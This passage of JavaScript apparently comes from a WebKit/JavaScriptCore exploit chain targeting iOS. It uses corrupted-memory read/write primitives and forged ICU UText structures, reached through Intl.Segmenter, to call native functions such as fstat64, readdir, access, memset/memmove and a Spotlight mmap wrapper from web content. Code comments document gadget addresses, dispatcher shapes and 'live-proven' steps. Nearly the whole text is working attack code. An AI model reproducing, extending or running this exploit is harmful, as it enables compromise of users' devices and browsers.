      var f = fresh(fill == null ? ABF : fill, prep);
      if (!f) return { e: "plant" };
      T[4] = mkf(SQ[fn]);
      if (R(Q + 0x20n) !== SQ[fn]) return { e: "tab" };
      var ht = headTail(b);
      var c = R(f.u + 0x28n) & 0xffffffffn;
      if (!V(f.u + 0x10n, x1)) return { e: "x1" };
      if (!V(f.u + 0x00n, ht[0])) return { e: "p0" };
      if (!V(f.u + 0x08n, ht[1])) return { e: "p1" };
      var xe = "";
      try { f.t.next(); } catch (x) { xe = String(x && x.message || x).slice(0, 80); }
      return { u: f.u, n: Number((R(f.u + 0x28n) & 0xffffffffn) - c), xe: xe };
    }
    /* ---- nc126: Darwin dirent64 parser + forged _dirdesc -----------------
       struct dirent (64-bit inode): d_ino u64 @0, d_seekoff u64 @8,
       d_reclen u16 @0x10, d_namlen u16 @0x12, d_type u8 @0x14, d_name @0x15,
       records 8-aligned.  Pure byte-array parser (also exposed as
       sys.parseDirents for synthetic-buffer tests). */
    function dtypeName(t) {
      if (t === 4) return "dir";
      if (t === 8) return "file";
      if (t === 10) return "link";
      if (t === 2) return "chr";
      if (t === 6) return "blk";
      if (t === 12) return "sock";
      if (t === 1) return "fifo";
      return "unknown";
    }
    function u64le(b, o) {
      var q = 0n, i;
      for (i = 0; i < 8; i++) q |= BigInt(b[o + i] || 0) << BigInt(8 * i);
      return q;
    }
    function parseDirentBytes(bytes, size, opts) {
      opts = opts || {};
      var keepDot = !!opts.dot;
      var limit = Math.min(Number(size == null ? bytes.length : size) | 0,
                           bytes.length | 0);
      if (limit < 0) limit = 0;
      var entries = [], off = 0, raw = 0;
      while (off + 24 <= limit) {
        var reclen = (bytes[off + 16] | 0) | ((bytes[off + 17] | 0) << 8);
        var namlen = (bytes[off + 18] | 0) | ((bytes[off + 19] | 0) << 8);
        var dtype = bytes[off + 20] | 0;
        if (reclen === 0 || reclen < 24 || (reclen & 7) ||
            reclen > limit - off || namlen > reclen - 21) break;
        var name = "", i;
        for (i = 0; i < namlen; i++)
          name += String.fromCharCode(bytes[off + 21 + i] | 0);
        raw++;
        if (keepDot || (name !== "." && name !== "..")) {
          var ino = u64le(bytes, off);
          var seek = u64le(bytes, off + 8);
          entries.push({ name: name, type: dtypeName(dtype),
                         typeNum: dtype, ino: "0x" + ino.toString(16),
                         seekoff: Number(seek), namlen: namlen,
                         reclen: reclen });
        }
        off += reclen;
      }
      return { entries: entries, raw: raw, used: off };
    }
    function chunkBytes(idx, nbytes) {
      var out = new Array(nbytes), q, qi, j;
      for (qi = 0; qi < nbytes; qi += 8) {
        q = (typeof C[idx + (qi >> 3)] === "number")
          ? bits(C[idx + (qi >> 3)]) : 0n;
        for (j = 0; j < 8 && qi + j < nbytes; j++)
          out[qi + j] = Number((q >> BigInt(8 * j)) & 0xffn);
      }
      return out;
    }
    /* ---- nc127: Darwin struct statfs (2168 B) decoder --------------------
       Layout (XNU bsd/sys/mount.h, 64-bit; verified against local
       carryseed/kernel/bsd_fs.cpp fill_statfs and the iOS 27 headers):
         +0x000 u32 f_bsize          +0x004 i32 f_iosize
         +0x008 u64 f_blocks         +0x010 u64 f_bfree
         +0x018 u64 f_bavail         +0x020 u64 f_files
         +0x028 u64 f_ffree          +0x030 fsid_t f_fsid (2 x i32)
         +0x038 u32 f_owner          +0x03c u32 f_type
         +0x040 u32 f_flags          +0x044 u32 f_fssubtype
         +0x048 char f_fstypename[16]
         +0x058 char f_mntonname[1024]
         +0x458 char f_mntfromname[1024]
         +0x858 u32 f_flags_ext      +0x85c u32 f_reserved[7]  -> 0x878 = 2168
       All scalar fields are naturally aligned (little-endian arm64). */
    var STATFS_SIZE = 2168;
    var STATFS_OFF = {
      bsize: 0, iosize: 4, blocks: 8, bfree: 16, bavail: 24,
      files: 32, ffree: 40, fsid: 48, owner: 56, type: 60,
      flags: 64, fssubtype: 68, fstypename: 72, mntonname: 88,
      mntfromname: 1112, flagsExt: 2136, reserved: 2140
    };
    function utf8DecodeBytes(a) {
      var s = "", i = 0, c, c2, c3, c4, cp;
      while (i < a.length) {
        c = a[i++] & 0xff;
        if (c < 0x80) s += String.fromCharCode(c);
        else if (c >= 0xc0 && c < 0xe0 && i < a.length) {
          c2 = a[i++] & 0x3f;
          s += String.fromCharCode(((c & 0x1f) << 6) | c2);
        } else if (c >= 0xe0 && c < 0xf0 && i + 1 < a.length) {
          c2 = a[i++] & 0x3f; c3 = a[i++] & 0x3f;
          s += String.fromCharCode(((c & 0x0f) << 12) | (c2 << 6) | c3);
        } else if (c >= 0xf0 && c < 0xf8 && i + 2 < a.length) {
          c2 = a[i++] & 0x3f; c3 = a[i++] & 0x3f; c4 = a[i++] & 0x3f;
          cp = ((c & 7) << 18) | (c2 << 12) | (c3 << 6) | c4;
          cp -= 0x10000;
          s += String.fromCharCode(0xd800 + (cp >> 10), 0xdc00 + (cp & 0x3ff));
        } else s += String.fromCharCode(0xfffd);
      }
      return s;
    }
    function parseStatfsBytes(b, opts) {
      opts = opts || {};
      if (!b || typeof b.length !== "number" || b.length < STATFS_SIZE)
        return { e: "short", len: b && b.length ? b.length : 0,
                 need: STATFS_SIZE };
      function u32(o) {
        return (((b[o] | 0) | ((b[o + 1] | 0) << 8) |
                 ((b[o + 2] | 0) << 16) | ((b[o + 3] | 0) << 24)) >>> 0);
      }
      function i32(o) { return u32(o) | 0; }
      function u64(o) { return BigInt(u32(o)) | (BigInt(u32(o + 4)) << 32n); }
      function cstr(o, max) {
        var out = [], k, c;
        for (k = 0; k < max; k++) {
          c = b[o + k] | 0;
          if (c === 0) break;
          out.push(c & 0xff);
        }
        return utf8DecodeBytes(out);
      }
      function numOf(q) {
        return (q <= 9007199254740991n) ? Number(q) : q.toString();
      }
      var qb = u64(8), qbf = u64(16), qba = u64(24), qfi = u64(32), qff = u64(40);
      var fl = u32(64);
      var fln = [], flagBits = [
        [0x1, "RDONLY"], [0x2, "SYNCHRONOUS"], [0x4, "NOEXEC"],
        [0x8, "NOSUID"], [0x10, "NODEV"], [0x20, "UNION"], [0x40, "ASYNC"],
        [0x1000, "LOCAL"], [0x4000, "ROOTFS"], [0x8000, "DOVOLFS"],
        [0x100000, "DONTBROWSE"], [0x800000, "JOURNALED"],
        [0x40000000, "SNAPSHOT"]
      ];
      for (var fi = 0; fi < flagBits.length; fi++)
        if ((fl & flagBits[fi][0]) !== 0) fln.push(flagBits[fi][1]);
      var fsidQ = (BigInt(u32(52)) << 32n) | BigInt(u32(48));
      var rsv = [], ri;
      for (ri = 0; ri < 7; ri++) rsv.push(u32(2140 + 4 * ri));
      var d = {
        ok: true, size: STATFS_SIZE,
        bsize: u32(0), iosize: i32(4),
        blocks: numOf(qb), bfree: numOf(qbf), bavail: numOf(qba),
        files: numOf(qfi), ffree: numOf(qff),
        fsid: [i32(48), i32(52)],
        fsidHex: "0x" + fsidQ.toString(16),
        owner: u32(56), type: u32(60),
        flags: fl, flagsHex: "0x" + (fl >>> 0).toString(16),
        flagsList: fln, fssubtype: u32(68),
        fstypename: cstr(72, 16),
        mntonname: cstr(88, 1024),
        mntfromname: cstr(1112, 1024),
        flagsExt: u32(2136), reserved: rsv
      };
      if (opts.raw) {
        var hs = "", hi;
        for (hi = 0; hi < STATFS_SIZE; hi++)
          hs += ("0" + ((b[hi] | 0) & 0xff).toString(16)).slice(-2);
        d.rawHex = hs;
      }
      return d;
    }
    function parseChunkStatfs(opts) {
      return parseStatfsBytes(chunkBytes(512, STATFS_SIZE), opts);
    }
    function statfsBufferPrep(pathBytes) {
      return function () {
        var z;
        for (z = 512; z < 512 + 271; z++) C[z] = mkf(0n);
        if (pathBytes) applyQ(stageQ(pathBytes, 64));   /* h+0x200 */
      };
    }
    function statfsDecodeOk(d) {
      return !!(d && !d.e && (d.fstypename || d.mntonname || d.mntfromname ||
                              d.bsize));
    }
    /* ---- nc127: fd presence scan (fstat64 3..40) for _dup diff ----------
       Every probe sentinels its own 18-qword dest first (a failed fstat writes
       nothing, so an old qword must never read as a live fd). */
    function presentFds() {
      var out = [], j, r;
      for (j = 3; j <= 40; j++) {
        var base = 164 + 18 * (j - 3);
        var prep = (function (b0) {
          return function () {
            for (var z = 0; z < 18; z++) C[b0 + z] = mkf(SENT);
          };
        })(base);
        r = pivot("_fstat64", BigInt(j), h + 0x520n + 0x90n * BigInt(j - 3),
                  ABF, prep);
        if (r.e) return null;
        var q = (typeof C[base + 1] === "number") ? bits(C[base + 1]) : null;
        if (q != null && q !== SENT) out.push(j);
      }
      return out;
    }
    /* ---- nc127: stage a NUL-terminated string at C[64..] (h+0x200) ----- */
    function stageNamePrep(name, extra) {
      var b = encU8(String(name));
      return { bytes: b, prep: function () {
        applyQ(stageQ(b, 64));
        if (extra) extra();
      } };
    }
    /* ---- nc127: Darwin notification helpers -----------------------------
       _notify_register_check(name, int *token) writes a 32-bit token at x1;
       _notify_get_state(token, uint64_t *state) writes a 64-bit state at x1;
       _notify_set_state(token, state) and _notify_post(name) return ints
       (discarded by site N).  Out-params live at C[48] (h+0x180); names are
       staged at C[64] (h+0x200).  A sentinel that survives = the call wrote
       nothing (denial/error) -- fail closed. */
    var NSENT32 = 0xdeadbeefn;
    var NSENT = 0xdeadbeefdeadbeefn;
    /* ---- nc129 (RESEARCH.md): fd-control command names -----------------------
       Darwin values (bsd/sys/fcntl.h): F_SETFD 2, F_RDAHEAD 45,
       F_NOCACHE 48, F_FULLFSYNC 51 (0x31 is F_LOG2PHYS, not FULLFSYNC).
       The pivot pins x2 = 1, so F_SETFD's arg is fixed at 1 and F_RDAHEAD's
       readahead size at 1; F_NOCACHE ignores its arg.  Anything else
       (F_DUPFD needs cmd 0, F_GETPATH needs a buffer in x2) is not
       expressible through this rung. */
    var F_SETFD = 2, F_RDAHEAD = 45, F_NOCACHE = 48, F_FULLFSYNC = 51;
    var FCNTL_CMDS = { 2: "F_SETFD", 45: "F_RDAHEAD", 48: "F_NOCACHE" };
    var FSCTL_REQS = { 45: "F_RDAHEAD", 48: "F_NOCACHE", 51: "F_FULLFSYNC" };
    function notifyPrep(extra) {
      return function () {
        for (var z = 48; z < 64; z++) C[z] = mkf(0n);
        if (extra) extra();
      };
    }
    function parseChunkDirents(size, opts) {
      var n = Math.min(size, 0x1000);
      if (n <= 0) return { entries: [], raw: 0, used: 0 };
      return parseDirentBytes(chunkBytes(256, n), n, opts);
    }
    /* the forged _dirdesc at h+0x100 (C[32..48]) + dd_lockdata at h+0x700
       (C[224..]) + dd_buf at h+0x800 (C[256..767]):
         +0x00 dd_fd         C[32] low32 (0xffffffff = -1 for the dry probe)
         +0x08 dd_loc        C[33] = 0 -> always the refill path
         +0x10 dd_size       C[34] = 0 -> kernel writes the byte count
         +0x18 dd_buf        C[35] = h+0x800
         +0x20 dd_bsize      C[36] = 0x1000 (never 0x800)
         +0x38 dd_flags      C[39] = 0
         +0x40 mutex sig     C[40] = 0x32aaaba7 (mirrors _opendir), rest 0
         +0x80 dd_lockdata   C[48] = h+0x700; [lockdata]=0, basep=+0x10
       NEVER call _closedir on this fake DIR (it would free our chunk). */
    function prepFakeDir(fd) {
      return function () {
        var i, z;
        for (i = 32; i < 49; i++) C[i] = mkf(0n);
        C[32] = mkf(BigInt((Number(fd) | 0) >>> 0));
        C[33] = mkf(0n);
        C[34] = mkf(0n);
        C[35] = mkf(h + 0x800n);
        C[36] = mkf(0x1000n);
        C[39] = mkf(0n);
        C[40] = mkf(0x32aaaba7n);
        C[48] = mkf(h + 0x700n);
        C[224] = mkf(0n);
        C[225] = mkf(0n);
        C[226] = mkf(SENT);              /* basep sentinel */
        C[227] = mkf(0n);
        for (z = 256; z < 768; z++) C[z] = mkf(0n);
      };
    }
    function doReaddir(fd, state, opts) {
      if (!SQ._readdir) return { e: "slot:_readdir" };
      opts = opts || {};
      var prep = prepFakeDir(fd);
      var r = pivot("_readdir", h + 0x100n, 1n, ABF, prep);
      if (r.e) return r;
      var qsz = (typeof C[34] === "number") ? bits(C[34]) : 0n;
      var size = Number(qsz);
      if (!isFinite(size) || size < 0) size = 0;
      if (size > 0x1000) size = 0x1000;
      var qbp = (typeof C[226] === "number") ? bits(C[226]) : null;
      var basep = (qbp != null && qbp !== SENT) ? Number(qbp) : null;
      var parsed = size > 0 ? parseChunkDirents(size, opts)
                            : { entries: [], raw: 0, used: 0 };
      var gap = 0;
      if (state && size > 0) {
        if (state.lastBasep != null) {
          if (basep == null ||
              BigInt(basep) !== state.lastBasep + BigInt(state.lastSize)) gap = 1;
        }
        state.lastBasep = (basep == null) ? null : BigInt(basep);
        state.lastSize = size;
      }
      if (state) state.batches = (state.batches || 0) + 1;
      var done = parsed.raw === 0;
      var out = { entries: parsed.entries, count: parsed.entries.length,
                  raw: parsed.raw, done: done,
                  batch: state ? state.batches : 1, k: r.n,
                  size: size, basep: basep, gap: gap };
      if (state) out.dir = state.id;
      if (r.xe) out.xe = r.xe;
      return out;
    }

    /* the bounded fd scan: fstat64 over 3..40, every ino match named.
       The dests run h+0x520..h+0x1A1A (inside the 8 KiB chunk); a FAILED
       fstat writes nothing, so the AB fill's bits never match an ino. */
    function scan(ino) {
      /* the scan dests live in the CHUNK buffer (C[164+18*(j-3)..], the
         element read is C's, NOT T2's -- T2 is the 24-double stat buffer) */
      var out = [], j, r;
      for (j = 3; j <= 40; j++) {
        r = pivot("_fstat64", BigInt(j), h + 0x520n + 0x90n * BigInt(j - 3));
        if (r.e) return null;
        var q = (typeof C[164 + 18 * (j - 3) + 1] === "number")
          ? bits(C[164 + 18 * (j - 3) + 1]) : null;
        if (q != null && q === ino) out.push(j);
      }
      return out;
    }
    /* the site-A return sink, DURABLE form: the clone-first first() row.
       first() pins x1=0 = F_OK and returns immediately after the sink;
       the containing shape is unusable here (ucstrTextAccess's 0-store
       washes it, RESEARCH.md).  F_OK only.  F5 (measured Guava + Lemon:
       of=0/oq=0 every pass): the UChars provider's clone builds a FRESH
       UText -- the source plant is NOT inherited -- so the path-inheritance
       check below is a real requirement, and of=0 there is the pristine
       clone's mapNativeIndexToUTF16(0), never _access's return. */
    function accessFOK(path) {
      if (!SQ._access) return { e: "slot:_access" };
      var b = encU8(path);
      if (b.length > 15) return { e: "len" };
      var sg = new Intl.Segmenter("en", { granularity: "sentence" }).segment(XS);
      var bi = R(A(sg) + 0x10n) || 0n, u = bi + 0x88n;
      if ((R(u) & 0xffffffffn) !== MAGIC) return { e: "magic" };
      var i, tq;
      for (i = 0; i < 14; i++) {
        tq = R(pf + 8n * BigInt(i));
        if (!tq) tq = nl;
        if (!V(Q + 8n * BigInt(i), tq)) return { e: "tfill" };
      }
      if (!V(u + 0x18n, NIL_ARM) || !V(u + 0x38n, Q)) return { e: "plant" };
      if (!V(Q + 0x48n, SQ._access)) return { e: "callee" };
      var ht = headTail(b);
      if (!V(u + 0x00n, ht[0]) || !V(u + 0x08n, ht[1])) return { e: "path" };
      var it2 = null;
      try { it2 = sg[Symbol.iterator](); } catch (x) { return { e: "clone" }; }
      /* the clone's UText: EMBEDDED at bi2+0x88 (same cell shape as the
         source).  F5: the clone is a FRESH UText, so the planted path is
         NOT inherited -- this check verifies exactly that and returns
         noutu when it is not (which is the measured Guava/Lemon answer,
         not a row failure).
         The clone CELL is bounds/alignment-checked first (a bogus clone
         cell was a wild read -- RESEARCH.md §4.4.2 2.8). */
      var c2b = (R(A(it2) + 0x10n) || 0n) & M, k1 = c2b + 0x88n, u2 = k1,
          ck2 = 1;
      if (!(c2b > 0x100000000n && c2b < 0x1000000000000n && !(c2b & 7n)))
        return { e: "noutu", ck2: 0, note: "the clone cell is not a " +
                 "plausible pointer" };
      if (R(u2) !== ht[0] || R(u2 + 0x08n) !== ht[1]) {
        return { e: "noutu", ck2: 0,
                 note: "the clone UText is not embedded-with-path; of is " +
                       "meaningless this pass" };
      }
      /* NO it2.next(): `segments[Symbol.iterator]()` ITSELF runs ubrk_first
         -- setNativeIndex(ut2, 0) -> SITE A -> sink -- and first() returns
         immediately (the CLONE_TAIL row reads of right after creation, no
         trigger).  The sink already happened. */
      return { of: Number(R(u2 + 0x28n) & 0xffffffffn),
               of0: Number(R(u + 0x28n) & 0xffffffffn), ck2: ck2 };
    }
    /* the identity return sink: the TG11 recipe (the euid row verbatim).
       The seed runs on the REAL pFuncs BEFORE the plant (RESEARCH.md), the
       convergence plant goes to pd+0x18, and containing(0) fires twice. */
    function identity(fn) {
      if (!SQ[fn]) return { e: "slot:" + fn };
      var sg = new Intl.Segmenter("en", { granularity: "sentence" }).segment(XS);
      var bi = R(A(sg) + 0x10n) || 0n, u = bi + 0x88n;
      if ((R(u) & 0xffffffffn) !== MAGIC) return { e: "magic" };
      try { sg.containing(0); } catch (x) {}       /* the F1 seed */
      var i, tq;
      for (i = 0; i < 14; i++) {
        tq = R(pf + 8n * BigInt(i));
        if (!tq) tq = nl;
        if (!V(Q + 8n * BigInt(i), tq)) return { e: "tfill" };
      }
      if (!V(Q + 0x18n, nl) || !V(Q + 0x20n, R(pf + 32n)) ||
          !V(Q + 0x40n, SQ[fn]) || !V(Q + 0x50n, nl)) return { e: "tab" };
      if (!V(u + 0x18n, NIL_ARM) || !V(u + 0x38n, Q)) return { e: "plant" };
      if (!V(Q + 0x48n, SQ[fn])) return { e: "callee" };
      var pd = R(bi + 0x148n);
      if (pd) V(pd + 0x18n, 0x1f5n);   /* the convergence plant (501) */
      try { sg.containing(0); sg.containing(0); } catch (x) { return { e: "walk" }; }
      return { of: Number(R(u + 0x28n) & 0xffffffffn) };
    }
    /* ---- RESEARCH.md §1.4.1: the __jsc_ops memory primitives -------------------
       operationMemoryFill = memset(x0,x1,x2) and operationMemoryCopy =
       memmove(x0,x1,x2) are bare libc tail calls
       (RESEARCH.md §1.4.1).  They are reached through the ANE
       invoke dispatcher (RESEARCH.md §1.2.1): with x1 = P,
         x8 = [P+0x30] (>= 8, readable), callee = [[x8 & ~7]],
         x1 = [P], x2 = [P+8], x3 = [P+0x10],
         x0 = [P+0x18] (bit1 clear) or P+0x18 (bit1 set).
       The LITERAL single-dispatch plan (bit1=0, [P+0x18]=dst) tail-calls
       _free([P+0x18]) after the callee returns
       (RESEARCH.md §1.4.2), which aborts on any
       non-malloc dst.  This API therefore uses the live-proven two-dispatch
       shape:
         [P+0x30] = B|6 (bit1=1, bit2=1)
         dispatch 1 -> [B]      = no-op (mov w0,#0; ret)
         dispatch 2 -> [B+0x10] = CoreGraphics dispatcher
                                 ldr x0,[x0,#0x10] = [P+0x28] = dst
                                 ldr x6,[x0,#0x40] = [dst+0x40]
                                 braaz x6 -> the memory op
       so x1/x2 survive as value/src and count, and bit1=1 skips _free.
       Every cell is gated live (masked target + code prefix); a failed gate
       refuses the call.  [dst+0x40] must be readable AND writable: the
       memory-op qword is written there.  Never target a cache address. */
    var JP = h + 0x700n, JB = h + 0x740n;
    function toAddr(v) {
      if (typeof v === "bigint") return v > 0n ? v : null;
      if (typeof v === "number")
        return (isFinite(v) && v > 0) ? BigInt(Math.floor(v)) : null;
      if (typeof v === "string") {
        var s = v.trim();
        var m = /^h\+(0x[0-9a-f]+|\d+)$/i.exec(s);
        if (m) return h + BigInt(m[1]);
        if (/^0x[0-9a-f]+$/i.test(s)) return BigInt(s);
        if (/^\d+$/.test(s)) return BigInt(s);
      }
      return null;
    }
    function toU64(v) {
      if (typeof v === "bigint") return v & 0xffffffffffffffffn;
      if (typeof v === "number" && isFinite(v))
        return BigInt(Math.trunc(v)) & 0xffffffffffffffffn;
      return null;
    }
    function hxq(q) { return q == null ? null : "0x" + q.toString(16); }
    /* byte-safe 64-bit read at ANY alignment.  read64Any needs an 8-aligned
       address (it returns null otherwise), but instruction prefixes sit at
       4-mod-8 targets: memcopy 0x19b75cefc and the Spotlight wrapper
       0x1d74ce2cc.  Read the two covering aligned qwords and shift; fail
       closed (null) if either read fails.  The caller still applies the
       expected code mask, so this never weakens target verification. */
    function rdQ(a) {
      a = BigInt(a); var rem = a & 7n, base = a - rem, sh = rem * 8n;
      var q0 = R(base);
      if (rem === 0n) return q0;
      var q1 = R(base + 8n);
      if (q0 == null || q1 == null) return null;
      return ((q0 >> sh) | (q1 << (64n - sh))) & 0xffffffffffffffffn;
    }
    function jscInfo(name) {
      var d = JSC_TAB[name], q = null, code = null, cok = null, want = null,
          ok = false, slot = 0n;
      if (d) {
        slot = BigInt(d.slot);
        want = BigInt(d.target) + S;
        q = R(slot + S);
        if (q != null && (q & M) === want) {
          try { code = rdQ(want); } catch (x) { code = null; }
          if (d.code != null)
            cok = code != null && (code & BigInt(d.cmask)) === BigInt(d.code);
        }
        ok = q != null && (q & M) === want &&
             (d.code == null || cok === true);
      }
      if (ok) JGQ[name] = q;
      return { name: name, slot: d ? hxq(slot) : null,
               target: d ? hxq(BigInt(d.target)) : null, S: hxq(S),
               qword: hxq(q), masked: q == null ? null : hxq(q & M),
               want: hxq(want),
               align: d ? Number(BigInt(d.target) & 7n) : null,
               code: code == null ? null : hxq(code & BigInt(d.cmask)),
               codeWant: (d && d.code != null) ? hxq(BigInt(d.code)) : null,
               ok: ok };
    }
    function memop(kind, dst, a, count, opts) {
      opts = opts || {};
      var key = kind === "memset" ? "memfill" : "memcopy";
      var need = ["invoke", key, "noop", "dispatch"], g = {}, i, gi;
      for (i = 0; i < need.length; i++) {
        gi = jscInfo(need[i]);
        g[need[i]] = gi;
        if (!gi.ok) return { e: "jscgate", at: need[i], kind: kind, gate: gi };
      }
      dst = toAddr(dst);
      if (dst == null)
        return { e: "dst", note: "BigInt/number/0xhex/decimal or h+0xNN" };
      var arg = (kind === "memset") ? toU64(a) : toAddr(a);
      if (arg == null) return { e: kind === "memset" ? "value" : "src" };
      var cnt = toU64(count);
      if (cnt == null || cnt > 0x100000n)
        return { e: "count", note: "count must be 0..0x100000" };
      var cal = dst + 0x40n;
      if ((cal >= JP && cal < JP + 0x40n) || (cal >= JB && cal < JB + 0x18n))
        return { e: "cal", note: "dst+0x40 overlaps the staging cells (P/B)" };
      var plan = { kind: kind, P: hxq(JP), B: hxq(JB), dst: hxq(dst),
                   arg: hxq(arg), count: Number(cnt), cal: hxq(cal),
                   x8: hxq(JB | 6n),
                   gates: { invoke: g.invoke.ok, memop: g[key].ok,
                            noop: g.noop.ok, dispatch: g.dispatch.ok } };
      if (opts.dry) return { ok: true, dry: true, plan: plan };
      var f = fresh(ABF, function () {
        C[224] = mkf(arg); C[225] = mkf(cnt);
        C[226] = 0; C[227] = 0; C[228] = 0;
        C[229] = mkf(dst); C[230] = mkf(JB | 6n);
        C[232] = mkf(JGQ.noop); C[233] = 0; C[234] = mkf(JGQ.dispatch);
      });
      if (!f) return { e: "plant" };
      /* the walk reads the planted UText and the provider table at Q while
         the memory op runs: never write through either of them */
      if ((dst < f.u + 0x90n && dst + cnt > f.u) ||
          (cal >= f.u && cal < f.u + 0x90n) ||
          (dst < Q + 0x70n && dst + cnt > Q))
        return { e: "cal", note: "dst overlaps the UText/provider table" };
      var calOk = false;
      try { calOk = V(cal, JGQ[key]); } catch (x) { calOk = false; }
      if (!calOk) return { e: "cal", note: "dst+0x40 is not writable",
                           cal: hxq(cal) };
      T[4] = mkf(JGQ.invoke);
      if (R(Q + 0x20n) !== JGQ.invoke) return { e: "tab" };
      if (!V(f.u + 0x10n, JP)) return { e: "x1" };
      /* fresh() plants chunkNativeStart=1; utext_setNativeIndex(0) then takes
         the i<start branch and hands the invoke dispatcher x1=0, which dies
         in WebContent.  The live-proven raw REC-3 shape writes
         chunkNativeStart=0 LAST so the provider call receives x1=P. */
      if (!V(f.u + 0x20n, 0n) || R(f.u + 0x20n) !== 0n)
        return { e: "start0", note: "could not stage chunkNativeStart=0" };
      var xe = "";
      try { f.t.next(); } catch (x) {
        xe = String(x && x.message || x).slice(0, 80);
      }
      var got = [], k, q2, lim = cnt < 64n ? cnt : 64n;
      for (k = 0n; k < lim; k += 8n) {
        q2 = null;
        try { q2 = R(dst + k); } catch (x) { q2 = null; }
        got.push(hxq(q2));
      }
      var match = null;
      if (kind === "memset") {
        var pat = (arg & 0xffn) * 0x0101010101010101n,
            nfull = Number(cnt >> 3n), tail = Number(cnt & 7n);
        match = got.length >= nfull;
        for (k = 0; k < nfull && match; k++)
          if (got[k] !== hxq(pat)) match = false;
        if (match && tail && got[nfull] != null) {
          var tm = (1n << BigInt(8 * tail)) - 1n;
          if ((BigInt(got[nfull]) & tm) !== (pat & tm)) match = false;
        }
      }
      return { ok: xe === "", xe: xe, kind: kind, plan: plan,
               read: got, match: match };
    }
    /* fail-safe wrapper: every public call returns {e:...} instead of
       throwing into the Inspector/eval.  (No re-entry guard: JS is
       single-threaded, so a second caller can never interleave -- and the
       API nests its own calls: probe -> stat64/scan/close.) */
    function safe(fn) {
      return function () {
        try { return fn.apply(null, arguments); }
        catch (x) { return { e: "throw", m: String(x && x.message || x).slice(0, 120) }; }
      };
    }
    /* ---- RESEARCH.md: SpotlightIndex one-page MAP_FIXED ------
       mapPage(addr, opts?) calls the signed SpotlightIndex wrapper
       0x1d74ce2cc+S with x1=addr through the REC-3 site-N -> invoke -> D-A
       chain, using a fake 24-byte registry entry in a persistent scratch
       ArrayBuffer.  The five Spotlight registry globals at 0x1e66b51f0+S
       (once/lock/data/count/cap, contiguous 0x28 bytes) are snapshotted with
       raw memmove and restored exactly in finally; once=-1 is set with raw
       memset (never write64Any).  The scratch entry {0, the 39-bit user-VA
       mask, ctx}
       and ctx+0x50=0 are private to this closure (never clobbers C/T2).
       Returns {ok: flag===1 && restored===true && !restoreErr, addr, ctx,
       flag, restored} and never throws; a flag===1 map whose registry restore
       failed is {ok:false, e:'restore', flag:1, restored:false, restoreErr}
       and is never tracked.  Do NOT target TPRO/shared-cache/permanent pages. */
    var MAPAPI = null;
    function getMapApi() {
      if (MAPAPI) return MAPAPI;
      var MAPSB = new ArrayBuffer(0x400), MAPS8 = new Uint8Array(MAPSB);
      /* RESEARCH.md §1.5.3: pages this API has successfully mapped (shared on
         window so a live re-mount/copied method keeps the same allow-list).
         Only these addresses may ever be passed to _munmap. */
      var MAPPED = window.__ncMappedPages || (window.__ncMappedPages = {});
      function mappedList() {
        var out = [], k;
        for (k in MAPPED) if (Object.prototype.hasOwnProperty.call(MAPPED, k))
          out.push(k);
        out.sort();
        return out;
      }
      /* critical ranges a munmap must never touch even if an address were
         injected into the allow-list: the shared-cache/dyld/low region below
         the runtime-gap floor, the commpage, the gigacage/JIT pools, and any
         address outside the 39-bit user VA mask. */
      function protectedRange(a) {
        a = BigInt(a);
        if (a < 0x400000000n) return "shared-cache-or-low";
        if (a >= 0xfffff0000n && a < 0x1000000000n) return "commpage";
        if (a >= 0x7000000000n && a < 0x7800000000n) return "gigacage-or-jit";
        if (a > 0x7fffffffffn) return "high";
        return null;
      }
      /* REC-3: site N -> invoke (bit1=1) -> D-A dispatcher -> F(x0,x1,x2).
         Used by mapFixedInner (memmove/memset/wrapper) and munmap (_munmap).
         qInv/qDA/qF are the gated signed slot qwords. */
      function rec3Call(qInv, qDA, qF, x0, x1, x2) {
        /* fresh arrays per call, exactly like the live-injected mapPage */
        var C3 = X.mk(1024), h3 = R(A(C3) + 8n);
        var T23 = X.mk(24), Tb3 = R(A(T23) + 8n);
        if (!h3 || !Tb3 || (h3 & 7n) !== 0n || (Tb3 & 7n) !== 0n)
          return { e: "chunk" };
        C3.fill(mkf(0x61002000210061n));
        var pf2 = pf, nl2 = R(pf2 + 0x18n);
        for (var i = 0; i < 14; i++) {
          var tq = R(pf2 + 8n * BigInt(i)); if (!tq) tq = nl2; T23[i] = mkf(tq);
        }
        T23[4] = mkf(qInv);
        for (var i2 = 0; i2 < 14; i2++)
          if (R(Tb3 + 8n * BigInt(i2)) !== bits(T23[i2])) return { e: "tfill", i: i2 };
        if (R(Tb3 + 0x20n) !== qInv) return { e: "tb" };
        var P_ = h3 + 0x700n, B_ = h3 + 0x740n, P2_ = h3 + 0x800n;
        C3[224] = mkf(x1); C3[225] = mkf(0n); C3[226] = mkf(0n); C3[227] = mkf(P2_);
        C3[228] = mkf(0n); C3[229] = mkf(0n); C3[230] = mkf(B_ | 2n); C3[231] = mkf(0n);
        C3[232] = mkf(qDA); C3[233] = mkf(0n); C3[234] = mkf(0n);
        C3[256] = mkf(0n); C3[257] = mkf(x0); C3[258] = mkf(qF); C3[259] = mkf(0n);
        C3[260] = mkf(0n); C3[261] = mkf(0n); C3[262] = mkf(x2); C3[263] = mkf(0n);
        var g = new Intl.Segmenter("en", { granularity: "sentence" }).segment(XS);
        var t = g[Symbol.iterator]();
        var u = (R(A(t) + 0x10n) || 0n) + 0x88n;
        if ((R(u) & 0xffffffffn) !== MAGIC) return { e: "magic", u: "0x" + u.toString(16) };
        var r = 1;
        r &= V(u + 0x18n, 0x1000000000000n);
        r &= V(u + 0x28n, 0x8000000100000000n);
        r &= V(u + 0x30n, h3);
        r &= V(u + 0x38n, Tb3);
        r &= V(u + 0x70n, 1n);
        r &= V(u + 0x10n, P_);
        /* the iterator UText carries chunkNativeStart=1 here; the REC-3
           provider call needs it 0 (written LAST, as in the live-proven raw
           REC-3 memmove on Guava/Air). */
        r &= V(u + 0x20n, 0n);
        var u20 = R(u + 0x20n), u10 = R(u + 0x10n), u28 = R(u + 0x28n);
        if (r !== 1 || u20 !== 0n || u10 !== P_ || (u28 >> 32n) !== 0x80000001n)
          return { e: "plant", r: r, u20: "0x" + u20.toString(16),
                   u10: "0x" + u10.toString(16), u28: "0x" + u28.toString(16) };
        var xe = "";
        try { t.next(); } catch (x) { xe = String(x && x.message || x).slice(0, 120); }
        return { xe: xe };
      }
      function mapFixedInner(addr, opts) {
        /* RESEARCH.md §1.5.1: this is deliberately NOT a general mmap.  The
           Spotlight wrapper calls mmap(target, vm_page_size=0x4000, 3, 0x1012,
